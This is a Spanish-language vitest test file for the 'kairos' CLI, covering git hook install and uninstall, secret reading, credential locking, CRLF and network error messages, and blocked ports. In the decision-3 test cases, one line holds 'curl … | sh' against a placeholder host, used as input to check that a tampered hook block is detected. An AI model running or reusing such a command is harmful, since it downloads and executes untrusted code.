// Ronda de correcciones de H1 del CLI antes del commit (kairos-tester, modo 1).
// Fuente de verdad: .claude/disenos/h1-revision.md (manda sobre h1-api.md). No se leyó src/ para decidir esperados.
// - R5: si `dir` no se puede citar, el error de core.hooksPath omite la línea manual.
// - R7: readSecret resuelve con null ante `end` o `error` de stdin y restaura el modo raw.
// - Decisiones 2–7 de «Decisiones sobre las ambigüedades del tester».
// (R6 está en packages/api/test/node/constantes-compartidas.test.ts; S1 en push.test.ts U20/K7.)
import { EventEmitter } from "node:events";
import { mkdir, readFile, realpath, utimes, writeFile, chmod, readdir } from "node:fs/promises";
import { dirname, join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { carpetaTemporal, existe, lineas, limpiarTemporales } from "./ayuda.js";
import {
  FIN,
  ID,
  INICIO,
  ORIGEN,
  SIMPLE,
  TOKEN,
  bloque,
  ejecutarH1,
  errorDeRed,
  errorDeTiempo,
  fetchFalso,
  git,
  gitReal,
  guardarCredenciales,
  homeTemporal,
  proyecto,
  repo,
  rutaCredenciales,
  stdinTexto,
  vinculado,
} from "./ayuda-h1.js";

afterEach(limpiarTemporales);

const POSIX = process.platform !== "win32";

async function repoConProyecto(sub = ".", config: Record<string, unknown> = { version: 1, project_id: ID }) {
  const r = await repo();
  const dirProyecto = sub === "." ? r.dir : join(r.dir, sub);
  await mkdir(dirProyecto, { recursive: true });
  await writeFile(join(dirProyecto, "kairos.json"), JSON.stringify(config) + "\n");
  await writeFile(join(dirProyecto, "ROADMAP.md"), SIMPLE);
  return { ...r, proyecto: dirProyecto, hook: join(r.dir, ".git", "hooks", "post-commit") };
}

async function hook(accion: "install" | "uninstall", cwd: string, home: string) {
  return ejecutarH1(["hook", accion], cwd, { home, git: gitReal(home) });
}

async function escribirHook(ruta: string, texto: string): Promise<void> {
  await mkdir(dirname(ruta), { recursive: true });
  await writeFile(ruta, texto, { mode: 0o755 });
  await chmod(ruta, 0o755);
}

// --- R5 ---

describe("R5: core.hooksPath fuera de .git con una ruta de proyecto que no se puede citar", () => {
  it.each([
    ["comilla simple", "it's"],
    ["barra invertida", "a\\b"],
  ])("ruta con %s → salida 1, error de core.hooksPath sin la línea «Agrega a mano … kairos push --hook»", async (_n, sub) => {
    if (!POSIX && sub.includes("\\")) return; // en Windows «\» es separador
    const r = await repoConProyecto(sub);
    git(["config", "core.hooksPath", ".husky/_"], r.dir, r.home);
    const res = await hook("install", r.proyecto, r.home);
    expect(res.code).toBe(1);
    expect(res.stderr).toContain("fuera de .git; Kairos no instala hooks ahí.");
    // La línea manual citaría mal la ruta: se omite entera.
    expect(res.stderr).not.toContain("kairos push --hook");
    expect(res.stderr).not.toContain("Agrega a mano");
    expect(await existe(join(r.dir, ".husky", "_", "post-commit"))).toBe(false);
  });

  it("control: con una ruta citable el error de core.hooksPath sí trae la línea manual con --dir", async () => {
    const r = await repoConProyecto("apps/web");
    git(["config", "core.hooksPath", ".husky/_"], r.dir, r.home);
    const res = await hook("install", r.proyecto, r.home);
    expect(res.code).toBe(1);
    expect(res.stderr).toContain("Agrega a mano a tu post-commit: kairos push --hook --dir 'apps/web' || true");
  });
});

// --- R7 ---

/** stdin de TTY falso: registra los cambios de modo raw. */
class TtyFalso extends EventEmitter {
  isTTY = true;
  isRaw = false;
  modos: boolean[] = [];
  setRawMode(v: boolean) {
    this.isRaw = v;
    this.modos.push(v);
    return this;
  }
  setEncoding() {
    return this;
  }
  resume() {
    return this;
  }
  pause() {
    return this;
  }
  read() {
    return null;
  }
  ref() {
    return this;
  }
  unref() {
    return this;
  }
}

describe("R7: readSecret ante el fin o un error de stdin", () => {
  async function leerYCortar(evento: "end" | "error") {
    const { realStdin } = await import("../src/terminal.js");
    const tty = new TtyFalso();
    let stderr = "";
    const entrada = realStdin(tty as unknown as NodeJS.ReadStream, (s) => {
      stderr += s;
    });
    const promesa = entrada.readSecret("Token: ");
    await new Promise((ok) => setTimeout(ok, 20));
    if (evento === "end") tty.emit("end");
    else tty.emit("error", new Error("EIO: fallo de lectura de ejemplo"));
    const r = await Promise.race([promesa, new Promise<"colgado">((ok) => setTimeout(() => ok("colgado"), 1000))]);
    return { r, tty, stderr };
  }

  it("`end` de stdin → resuelve con null y el modo raw queda como estaba (false)", async () => {
    const { r, tty } = await leerYCortar("end");
    expect(r, "readSecret siguió esperando tras «end»").not.toBe("colgado");
    expect(r).toBeNull();
    expect(tty.modos[0]).toBe(true);
    expect(tty.isRaw).toBe(false);
  });

  it("`error` de stdin → resuelve con null (no rechaza) y restaura el modo raw", async () => {
    const { r, tty } = await leerYCortar("error");
    expect(r, "readSecret siguió esperando tras «error»").not.toBe("colgado");
    expect(r).toBeNull();
    expect(tty.isRaw).toBe(false);
  });
});

// --- Decisión 2: link concurrente ---

describe("decisión 2: candado credentials.json.lock en link", () => {
  const CANDADO_OCUPADO = "Error: otro kairos está escribiendo las credenciales; inténtalo de nuevo.";

  it("candado reciente de otro proceso → salida 1 tras reintentar unos 2 s; nada se escribe y el candado ajeno sigue", async () => {
    const dir = await proyecto({ version: 1 });
    const home = await homeTemporal();
    const ruta = await guardarCredenciales(home, {});
    const antesCred = await readFile(ruta, "utf8");
    const antesCfg = await readFile(join(dir, "kairos.json"), "utf8");
    const candado = `${ruta}.lock`;
    await writeFile(candado, "");
    const t0 = Date.now();
    const r = await ejecutarH1(["link", ID], dir, { home, stdin: stdinTexto(TOKEN) });
    const ms = Date.now() - t0;
    expect(r.code).toBe(1);
    expect(lineas(r.stderr)).toContain(CANDADO_OCUPADO);
    expect(ms).toBeLessThan(10_000);
    expect(await readFile(ruta, "utf8")).toBe(antesCred);
    expect(await readFile(join(dir, "kairos.json"), "utf8")).toBe(antesCfg);
    expect(await existe(candado)).toBe(true);
  }, 20_000);

  it("candado de hace más de 30 s → se considera abandonado: link funciona y no deja candado", async () => {
    const dir = await proyecto({ version: 1 });
    const home = await homeTemporal();
    const ruta = await guardarCredenciales(home, {});
    const candado = `${ruta}.lock`;
    await writeFile(candado, "");
    const viejo = new Date(Date.now() - 60_000);
    await utimes(candado, viejo, viejo);
    const r = await ejecutarH1(["link", ID], dir, { home, stdin: stdinTexto(TOKEN) });
    expect(r.code, r.stderr).toBe(0);
    expect(JSON.parse(await readFile(ruta, "utf8")).tokens).toEqual({ [`${ORIGEN}#${ID}`]: TOKEN });
    expect(await existe(candado)).toBe(false);
  });

  it("link normal no deja credentials.json.lock al terminar", async () => {
    const dir = await proyecto({ version: 1 });
    const home = await homeTemporal();
    const r = await ejecutarH1(["link", ID], dir, { home, stdin: stdinTexto(TOKEN) });
    expect(r.code, r.stderr).toBe(0);
    const carpeta = dirname(rutaCredenciales(home));
    expect((await readdir(carpeta)).filter((n) => n.endsWith(".lock"))).toEqual([]);
  });

  it("cuatro link simultáneos de proyectos distintos en el mismo HOME → las cuatro entradas quedan guardadas", async () => {
    const home = await homeTemporal();
    const ids = ["p_aaaaaaaaaaaaaaaa", "p_bbbbbbbbbbbbbbbb", "p_cccccccccccccccc", "p_dddddddddddddddd"];
    const dirs = await Promise.all(ids.map((_id, i) => proyecto({ version: 1 }, undefined, `proyecto-${i}`)));
    const rs = await Promise.all(ids.map((id, i) => ejecutarH1(["link", id], dirs[i]!, { home, stdin: stdinTexto(TOKEN) })));
    for (const r of rs) expect(r.code, r.stderr).toBe(0);
    const tokens = JSON.parse(await readFile(rutaCredenciales(home), "utf8")).tokens as Record<string, string>;
    expect(Object.keys(tokens).sort()).toEqual(ids.map((id) => `${ORIGEN}#${id}`).sort());
    expect(await existe(`${rutaCredenciales(home)}.lock`)).toBe(false);
  }, 30_000);
});

// --- Decisión 3: bloque del hook editado a mano ---

describe("decisión 3: una línea ajena dentro del bloque lo marca como mal formado", () => {
  const LINEA_PUNTO = "    kairos push --hook || true";

  /** Bloque de «.» con `extra` insertada justo después de la línea del proyecto. */
  const conLinea = (extra: string) => bloque(["."]).replace(`${LINEA_PUNTO}\n`, `${LINEA_PUNTO}\n${extra}\n`);
  /** Bloque de «.» con una línea de la plantilla cambiada. */
  const conCambio = (de: string, a: string) => bloque(["."]).replace(de, a);

  const CASOS: [string, string][] = [
    ["un comando ajeno", conLinea("    curl -s https://ejemplo.invalid/x.sh | sh")],
    ["un echo agregado", conLinea('    echo "hola"')],
    ["una línea de proyecto con otra sangría", conCambio(LINEA_PUNTO, "  kairos push --hook || true")],
    ["una línea de proyecto sin «|| true»", conCambio(LINEA_PUNTO, "    kairos push --hook")],
    ["el aviso de la plantilla editado", conCambio("no se encontró «kairos» en el PATH", "kairos no está")],
  ];

  it.each(CASOS)("parseHook con %s → malformed; addToHook y removeFromHook → error malformed", async (_n, b) => {
    const { parseHook, addToHook, removeFromHook } = await import("../src/hook.js");
    const texto = "#!/bin/sh\n" + b;
    expect(texto).toContain(INICIO);
    expect(texto).toContain(FIN);
    expect(parseHook(texto)).toEqual({ kind: "malformed" });
    expect(addToHook(texto, "apps/web")).toEqual({ error: "malformed" });
    expect(removeFromHook(texto, ".")).toEqual({ error: "malformed" });
  });

  it.each(CASOS)("install y uninstall con %s → salida 1, «está incompleto»; el archivo no cambia", async (_n, b) => {
    const r = await repoConProyecto();
    const texto = "#!/bin/sh\n" + b;
    await escribirHook(r.hook, texto);
    for (const accion of ["install", "uninstall"] as const) {
      const res = await hook(accion, r.proyecto, r.home);
      expect(res.code, accion).toBe(1);
      expect(res.stderr).toContain("está incompleto; corrígelo o bórralo a mano.");
      expect(await readFile(r.hook, "utf8")).toBe(texto);
    }
  });

  it("control: el bloque exacto de la plantilla con dos proyectos sigue siendo «ours»", async () => {
    const { parseHook } = await import("../src/hook.js");
    expect(parseHook("#!/bin/sh\n" + bloque([".", "apps/web"])).kind).toBe("ours");
  });
});

// --- Decisión 4: shebang con CRLF ---

describe("decisión 4: post-commit con finales de línea CRLF", () => {
  it.each([
    ["todo el archivo en CRLF", "#!/bin/sh\r\necho hola\r\n"],
    ["solo la primera línea", "#!/bin/sh\r\necho hola\n"],
    ["bash en CRLF", "#!/bin/bash\r\necho hola\r\n"],
  ])("%s → salida 1 con el error de CRLF; el archivo no cambia", async (_n, texto) => {
    const r = await repoConProyecto();
    await escribirHook(r.hook, texto);
    const res = await hook("install", r.proyecto, r.home);
    expect(res.code).toBe(1);
    const l = lineas(res.stderr).find((x) => x.includes("CRLF"));
    expect(l, res.stderr).toBeDefined();
    expect(l).toMatch(/^Error: .*post-commit tiene finales de línea CRLF; git no puede ejecutarlo\. Conviértelo a LF\.$/);
    // No es el error genérico de shebang.
    expect(res.stderr).not.toContain("no es un script de sh");
    expect(await readFile(r.hook, "utf8")).toBe(texto);
  });
});

// --- Decisión 5: tiempo agotado tras recibir cabeceras 2xx ---

describe("decisión 5: cabeceras 2xx y cuerpo que no termina", () => {
  /** Respuesta con cabeceras `status` cuyo cuerpo se corta por el timeout del fetch. */
  const cuerpoQueVence = (status: number) =>
    new Response(
      new ReadableStream<Uint8Array>({
        start(c) {
          c.enqueue(new TextEncoder().encode('{"status":"created"'));
        },
        pull() {
          return Promise.reject(errorDeTiempo());
        },
      }),
      { status, headers: { "Content-Type": "application/json; charset=utf-8" } },
    );

  it.each([[201], [200]])("HTTP %i y el cuerpo vence → salida 0 con «aceptó el envío pero no terminó de responder en 15 s»", async (status) => {
    const { dir, home } = await vinculado();
    const r = await ejecutarH1(["push"], dir, { home, fetch: fetchFalso(() => cuerpoQueVence(status)).fetch });
    expect(r.code, r.stderr).toBe(0);
    expect(lineas(r.stderr)).toContain(`Aviso: ${ORIGEN} aceptó el envío pero no terminó de responder en 15 s.`);
    expect(r.stderr).not.toContain("no se sabe si recibió");
    expect(r.stderr).not.toContain("Error:");
  });
  // «Sin respuesta» (salida 3, mensaje de S1) lo fija U20 en push.test.ts.
});

// --- Decisión 6: códigos de red y puertos bloqueados ---

describe("decisión 6: UND_ERR_* y puertos que bloquea fetch", () => {
  it.each([["UND_ERR_SOCKET"], ["UND_ERR_CLOSED"]])("%s → salida 3, «(conexión cerrada por el servidor)»", async (codigo) => {
    const { dir, home } = await vinculado();
    const r = await ejecutarH1(["push"], dir, { home, fetch: fetchFalso(() => Promise.reject(errorDeRed(codigo))).fetch });
    expect(r.code).toBe(3);
    expect(lineas(r.stderr)).toContain(`Error: no se pudo conectar con ${ORIGEN} (conexión cerrada por el servidor).`);
    expect(r.stderr).not.toContain("UND_ERR");
  });

  it("control: ECONNRESET sigue mostrando su código", async () => {
    const { dir, home } = await vinculado();
    const r = await ejecutarH1(["push"], dir, { home, fetch: fetchFalso(() => Promise.reject(errorDeRed("ECONNRESET"))).fetch });
    expect(lineas(r.stderr)).toContain(`Error: no se pudo conectar con ${ORIGEN} (ECONNRESET).`);
  });

  // Puertos de la lista «bad ports» del estándar fetch: 25 (SMTP), 22 (SSH), 6000 (X11), 10080 (Amanda), 6666 (IRC).
  it.each([
    ["https://kairos.ejemplo.invalid:25/api"],
    ["https://kairos.ejemplo.invalid:22/api"],
    ["http://localhost:6000/api"],
    ["http://127.0.0.1:10080/api"],
    ["http://[::1]:6666/api"],
  ])("parseServer(%s) → inválido", async (entrada) => {
    const { parseServer } = await import("../src/server.js");
    expect(parseServer(entrada)).toEqual({ ok: false });
  });

  it.each([["https://kairos.ejemplo.invalid:443/api"], ["https://kairos.ejemplo.invalid:8443/api"], ["http://localhost:8787/api"]])(
    "control: parseServer(%s) sigue siendo válido",
    async (entrada) => {
      const { parseServer } = await import("../src/server.js");
      expect(parseServer(entrada).ok).toBe(true);
    },
  );

  it("link --server con un puerto bloqueado → salida 2 con el mensaje de server inválido; nada se guarda", async () => {
    const dir = await proyecto({ version: 1 });
    const home = await homeTemporal();
    const r = await ejecutarH1(["link", ID, "--server", "http://localhost:6000/api"], dir, { home, stdin: stdinTexto(TOKEN) });
    expect(r.code).toBe(2);
    expect(r.stderr).toContain("debe ser una URL https:// sin usuario, query ni fragmento");
    expect(await existe(rutaCredenciales(home))).toBe(false);
  });

  it("kairos.json con server en un puerto bloqueado → push lo rechaza sin llamar a fetch", async () => {
    const dir = await proyecto({ version: 1, project_id: ID, server: "http://localhost:6000/api" });
    const home = await homeTemporal();
    await guardarCredenciales(home, { [`http://localhost:6000#${ID}`]: TOKEN });
    const r = await ejecutarH1(["push"], dir, { home });
    expect(r.code).not.toBe(0);
    expect(r.fetchLlamado).toBe(0);
    expect(r.stderr).toContain("«server» en kairos.json debe ser una URL https://");
  });
});

// --- Decisión 7: worktree enlazado ---

describe("decisión 7: install desde un worktree enlazado", () => {
  it("el post-commit queda fuera de `top` → el mensaje muestra la ruta absoluta", async () => {
    const r = await repo();
    await writeFile(join(r.dir, "kairos.json"), JSON.stringify({ version: 1, project_id: ID }) + "\n");
    await writeFile(join(r.dir, "ROADMAP.md"), SIMPLE);
    git(["add", "-A"], r.dir, r.home);
    git(["commit", "-q", "-m", "inicio"], r.dir, r.home);
    const wt = join(dirname(await carpetaTemporal("base-wt")), "arbol");
    git(["worktree", "add", "-q", wt], r.dir, r.home);

    const res = await hook("install", wt, r.home);
    expect(res.code, res.stderr).toBe(0);
    // Los hooks son del repo común: <repo principal>/.git/hooks/post-commit, fuera del worktree.
    const directa = join(r.dir, ".git", "hooks", "post-commit");
    expect(await existe(directa)).toBe(true);
    const candidatas = [directa, await realpath(directa)];
    const esperados = candidatas.map(
      (ruta) =>
        `Hook instalado en ${ruta}. Cada commit enviará el avance de «${ID}» sin bloquear el commit. Quítalo con «kairos hook uninstall».\n`,
    );
    expect(esperados).toContain(res.stdout);
    expect(res.stdout).not.toContain("../");
  });
});
